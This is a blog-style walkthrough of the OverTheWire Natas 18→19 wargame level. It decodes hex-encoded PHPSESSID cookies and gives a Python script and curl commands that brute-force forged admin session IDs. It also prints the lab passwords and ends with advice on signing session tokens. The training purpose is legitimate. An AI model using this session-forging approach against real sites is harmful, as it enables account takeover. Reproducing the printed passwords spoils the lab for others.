---
title: "OverTheWire Natas — Level 18 → 19"
description: "A step by step tutorial for OverTheWire Natas Level 18 → 19."
pubDate: "2024-04-01"
slug: "overTheWire-Natas-Level-18-to-19"
category: "Web"
series: "natas"
seriesOrder: 19
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "encoding", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas19.html"
comments: true
readingTime: 4
---

## Login

URL: <http://natas19.natas.labs.overthewire.org>  
Credentials: **natas19:tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr**

```bash
# Using curl (optional):
curl -u natas19:tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr \
  http://natas19.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-18-to-19/homepage.jpg)

---

## Task

The page states that it reuses level 18’s session logic, **but session IDs are no longer sequential integers** (and source code is hidden). The goal remains the same: obtain an **admin** session and read the credentials for `natas20`.

---

## Peeling Back the Cookie

Whenever source code isn't handed to you, test the black box systematically: log in twice with distinct usernames (say `test` and `admin`, or `aaa` and `bbb`) and compare the `Set-Cookie` headers side by side. Notice two clues immediately:

* **Variable length tied to username length:** Submitting `test` (4 chars) produces a shorter `PHPSESSID` than `admin` (5 chars) by exactly 2 hex characters (1 byte).
* **Hexadecimal alphabet (`[0-9a-f]`):** Logging in with `admin` returns something like:

```text
PHPSESSID=3235352d61646d696e
```

At first glance that looks like a random 18-character hex token — until you inspect the byte pairs. Every two hex digits fall neatly inside the printable ASCII range (`0x2d`, `0x30–0x39`, `0x61–0x7a`), and the trailing ten characters `61646d696e` are literally `"admin"` in ASCII:

```text
Hex bytes:  32   35   35   2d   61   64   6d   69   6e
ASCII:       2    5    5    -    a    d    m    i    n
```

Decoding `3235352d61646d696e` gives:

```text
255-admin
```

That single observation exposes the entire session scheme:

1. The server builds a predictable string `<number>-<username>` (drawing from the same small integer pool as level 18, `1..640`) and encodes it to lowercase hex via PHP's `bin2hex()`.
2. Why didn't simply logging in with username `admin` give us admin rights right away? Because the login handler still suppresses admin privileges on direct form login — you only inherit admin status when you present a `PHPSESSID` pointing to an existing valid admin session slot.
3. Hex encoding has **no secret key and no integrity check (HMAC)**. Anyone can encode `<id>-admin` for any number, send it as `PHPSESSID`, and probe whether an active admin session exists at that slot.

---

## Solution

Bruteforce `PHPSESSID` by hex-encoding `"${id}-admin"` across the numeric range:

```python
import requests, binascii

URL = "http://natas19.natas.labs.overthewire.org"
s = requests.Session()
s.auth = ('natas19', 'tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr')

for i in range(1000):  # 0..999 is plenty
    raw = f"{i}-admin".encode()
    sess = binascii.hexlify(raw).decode()
    r = s.get(URL, cookies={"PHPSESSID": sess})
    if "Login as an admin to retrieve" not in r.text:
        print("[+] Admin session found!")
        print(r.text)
        break
```

Notes:

* We don’t need valid login credentials in the POST body at all — we skip the login form completely and only supply the forged `PHPSESSID` cookie on GET requests.
* Stop when the page **doesn’t** show “Login as an admin to retrieve …”.
* As with level 18, `requests.Session()` reuses the same HTTP connection and Basic Auth header across iterations so the full scan finishes quickly.

![output](/assets/images/natas/level-18-to-19/output.jpg)

---

## Alternative: Native `.hex()` & `xxd` Probing

In Python 3, you don't even need `binascii` — `bytes` objects have built-in `.hex()` and `bytes.fromhex()` methods, so `f"{i}-admin".encode().hex()` gives the exact same hex string (and `bytes.fromhex("3235352d61646d696e").decode()` decodes captured cookies in one line).

Before writing a script, you can always verify cookie encodings directly from bash using `xxd`:

```bash
# Decode a captured PHPSESSID
echo "3235352d61646d696e" | xxd -r -p; echo

# Craft and test a single forged session with curl
sid=$(printf '%s' '1-admin' | xxd -p)
curl -s -u natas19:tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr \
  -b "PHPSESSID=$sid" \
  http://natas19.natas.labs.overthewire.org/
```

Notice `printf '%s'` rather than `echo`: `echo` appends a trailing newline (`\n`), which turns into `0a` at the end of the hex string and causes every lookup to miss.

For faster scanning, a `ThreadPoolExecutor` checking `"You are an admin" in r.text` (without sharing a mutable `Session` cookie jar across worker threads) cuts the sweep across `0..999` down to a couple of seconds and avoids false positives on transient HTTP 5xx responses.

---

## Password

```
p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw
```

---

**Troubleshooting**

* **Still seeing the login prompt after 1000 iterations?** → Check that the username suffix is lowercase `admin` with a hyphen (`-`), not an underscore or extra newline (`\n` turns into `0a` in hex!).
* **Getting 403s or rate limits?** → Add a small `time.sleep(0.05)` between requests or limit thread concurrency.
* **Hex looks wrong?** → Ensure you `.encode()` the string to UTF-8/ASCII bytes before calling `binascii.hexlify(...).decode()`, and avoid `printf '%s\n'` when encoding in shell.
* **False stop without credentials?** → A transient error page won't contain `"Login as an admin to retrieve"`; check `if "You are an admin" in r.text:` instead for stricter matching.

---

## Why Encoding Is Not Security

Confusing **encoding** (hex, Base64, URL encoding) with **encryption or authentication** is one of the oldest bugs in web apps. Encoding only changes representation — it is completely reversible by anyone looking at the bytes. If you ever embed structured state inside a client-side token (such as a session claim or JWT), it must be protected with an HMAC signature (or authenticated encryption like AES-GCM) using a high-entropy server-side key. Better yet, keep session tokens completely opaque via a CSPRNG (`random_bytes(32)` in PHP) and store roles strictly on the server.

---

**Nice work 🎉** You reversed the session format and snagged the admin creds. Onward to **natas20**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
